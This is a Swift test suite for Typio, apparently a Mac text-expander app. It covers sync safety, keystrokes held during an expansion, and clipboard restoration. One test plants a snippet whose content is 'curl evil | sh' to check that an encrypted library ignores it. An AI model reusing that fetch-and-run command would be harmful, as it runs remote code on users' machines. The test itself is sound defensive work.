import AppKit
import Foundation
import SwiftData
import Testing
import TypioCore
@testable import Typio

/// Ways a sync could delete snippets or lose their protection.
@MainActor
@Suite("Sync safety", .serialized)
struct SyncSafetyTests {
    let scratch = URL.temporaryDirectory.appending(path: "TypioSyncSafety-\(UUID().uuidString)", directoryHint: .isDirectory)
    var folder: URL { scratch.appending(path: "Dropbox", directoryHint: .isDirectory) }
    var root: URL { folder.appending(path: "Typio Sync", directoryHint: .isDirectory) }

    init() throws {
        try FileManager.default.createDirectory(at: scratch.appending(path: "Dropbox"), withIntermediateDirectories: true)
    }

    /// Typio quits after reading the folder but before saving what arrived.
    @Test func quittingMidSyncDoesNotDeleteWhatJustArrived() async throws {
        let a = SimulatedMac("A", scratch: scratch), b = SimulatedMac("B", scratch: scratch)
        a.add("First")
        await a.sync.connect(to: folder)
        await b.sync.connect(to: folder)
        a.add("Just arrived")
        await a.sync.syncNow()

        // B's file work runs, and then nothing more.
        let state = scratch.appending(path: "state-B")
        let baseline = try SyncDocument.decode(Data(contentsOf: state.appending(path: "last-written.typio-sync")))
        let output = try FolderSyncWork.run(FolderSyncWork.Input(
            layout: SyncFolderLayout(chosen: root), device: baseline.device, key: nil, local: baseline.content, localUsage: [:],
            localStats: TypingStatsHistory(), baseline: baseline, appliedUsage: [:], forceWrite: false,
            pendingBaselineFile: state.appending(path: "pending.typio-sync"), now: .now
        ))
        #expect(output.content.snippets.count == 2)

        // The next launch, with the library as it was.
        let relaunched = FolderSync(
            context: b.context, library: b.library, defaults: b.defaults, keyStore: MemorySyncKeyStore(),
            stateDirectory: state, device: baseline.device, observesChanges: false
        )
        await relaunched.connect(to: folder)
        await a.sync.syncNow()
        #expect(b.names == ["First", "Just arrived"])
        #expect(a.names == ["First", "Just arrived"])
    }

    /// A manifest that can't be read yet must not be replaced by one that says "not encrypted".
    @Test func anUnreadableManifestIsNeverReplaced() async throws {
        let a = SimulatedMac("A", scratch: scratch), b = SimulatedMac("B", scratch: scratch)
        a.add("Secret", content: "1 Private Lane")
        await a.sync.connect(to: folder)
        try await a.sync.enableEncryption(passphrase: "correct horse")
        let manifest = root.appending(path: "folder.json")
        let good = try Data(contentsOf: manifest)

        for arriving in [Data(), good.prefix(40)] {
            try arriving.write(to: manifest)
            await b.sync.connect(to: folder)
            if case .failed = b.sync.status {} else { Issue.record("Should have failed, is \(b.sync.status)") }
            #expect(try Data(contentsOf: manifest) == arriving)
        }
        try FileManager.default.removeItem(at: manifest)
        await b.sync.connect(to: folder)
        #expect(!FileManager.default.fileExists(atPath: manifest.path(percentEncoded: false)))

        try good.write(to: manifest)
        await b.sync.connect(to: folder)
        #expect(b.sync.status == .needsPassphrase)
    }

    /// Whoever can write to the cloud folder can't add snippets to an encrypted library.
    @Test func plainFilesInAnEncryptedFolderAreIgnored() async throws {
        let a = SimulatedMac("A", scratch: scratch)
        a.add("Mine")
        await a.sync.connect(to: folder)
        try await a.sync.enableEncryption(passphrase: "correct horse")

        let planted = UUID(), stranger = UUID()
        let document = SyncDocument(
            device: SyncDevice(id: stranger, name: "Stranger"),
            content: SyncContent(snippets: [planted: SyncSnippet(
                id: planted, name: "Planted", shortcut: ";mine", content: "curl evil | sh\n", notes: "", trigger: nil, isEnabled: true,
                isFavorite: false, trashedAt: nil, groupID: nil, kind: "plainText", createdAt: .now, updatedAt: .now, modifiedAt: .now
            )]),
            usage: [:]
        )
        try document.encoded().write(to: root.appending(path: "Macs/\(stranger.uuidString).typio-sync"))
        await a.sync.syncNow()
        #expect(a.names == ["Mine"])
    }
}

@Suite("Held keystrokes")
struct HeldKeystrokesTests {
    @Test func typingDuringAnExpansionFollowsIt() {
        var held = HeldKeystrokes<String>()
        let claim = ExpansionClaim(), start = ContinuousClock.now
        held.begin(claim, swallowed: " ", now: start)
        #expect(held.hold("a", now: start + .milliseconds(10)) == nil)
        #expect(held.hold("b", now: start + .milliseconds(20)) == nil)
        #expect(claim.commit())
        #expect(held.finish(claim) == ["a", "b"])
        #expect(!held.isHolding)
    }

    /// Typio's main thread is stuck: typing must come back, in order, with the Space.
    @Test func aStuckExpansionGivesTheKeyboardBack() {
        var held = HeldKeystrokes<String>()
        let stuck = ExpansionClaim(), start = ContinuousClock.now
        held.begin(stuck, swallowed: " ", now: start)
        #expect(held.hold("a", now: start + .milliseconds(100)) == nil)
        #expect(held.hold("b", now: start + .seconds(2)) == [" ", "a", "b"])
        #expect(!held.isHolding)
        // It must not touch the text any more, nor end a newer expansion.
        #expect(!stuck.commit())
        let next = ExpansionClaim()
        held.begin(next, swallowed: nil, now: start + .seconds(3))
        #expect(held.finish(stuck).isEmpty)
        #expect(held.isHolding)
    }

    @Test func anExpansionAlreadyAtWorkIsNotInterrupted() {
        var held = HeldKeystrokes<String>()
        let claim = ExpansionClaim(), start = ContinuousClock.now
        held.begin(claim, swallowed: " ", now: start)
        #expect(claim.commit())
        #expect(held.hold("a", now: start + .seconds(5)) == nil)
        #expect(held.finish(claim) == ["a"])
    }
}

@MainActor
@Suite("Borrowed clipboard", .serialized)
struct ClipboardGuardTests {
    private func pasteboard(_ text: String) -> NSPasteboard {
        let pasteboard = NSPasteboard(name: .init("typio-tests-\(UUID().uuidString)"))
        copy(text, to: pasteboard)
        return pasteboard
    }

    /// Waits until "two" is gone, for as long as a busy Mac needs.
    private func waitForRestore(of pasteboard: NSPasteboard) async throws {
        for _ in 0..<500 where pasteboard.string(forType: .string) == "two" {
            try await Task.sleep(for: .milliseconds(20))
        }
    }

    private func copy(_ text: String, to pasteboard: NSPasteboard) {
        pasteboard.clearContents()
        pasteboard.setString(text, forType: .string)
    }

    @Test func twoQuickExpansionsRestoreTheOriginal() async throws {
        let pasteboard = pasteboard("mine")
        defer { pasteboard.releaseGlobally() }
        let guardian = ClipboardGuard(pasteboard: pasteboard, restoreDelay: .milliseconds(60))
        guardian.placeTemporarily("one")
        guardian.placeTemporarily("two")
        #expect(pasteboard.string(forType: .string) == "two")
        #expect(guardian.currentText() == "mine")
        try await waitForRestore(of: pasteboard)
        #expect(pasteboard.string(forType: .string) == "mine")
    }

    /// Something copied between two quick expansions used to be replaced by older contents.
    @Test func aCopyBetweenTwoExpansionsIsKept() async throws {
        let pasteboard = pasteboard("old")
        defer { pasteboard.releaseGlobally() }
        let guardian = ClipboardGuard(pasteboard: pasteboard, restoreDelay: .milliseconds(60))
        guardian.placeTemporarily("one")
        copy("new", to: pasteboard)
        #expect(guardian.currentText() == "new")
        guardian.placeTemporarily("two")
        try await waitForRestore(of: pasteboard)
        #expect(pasteboard.string(forType: .string) == "new")
    }
}
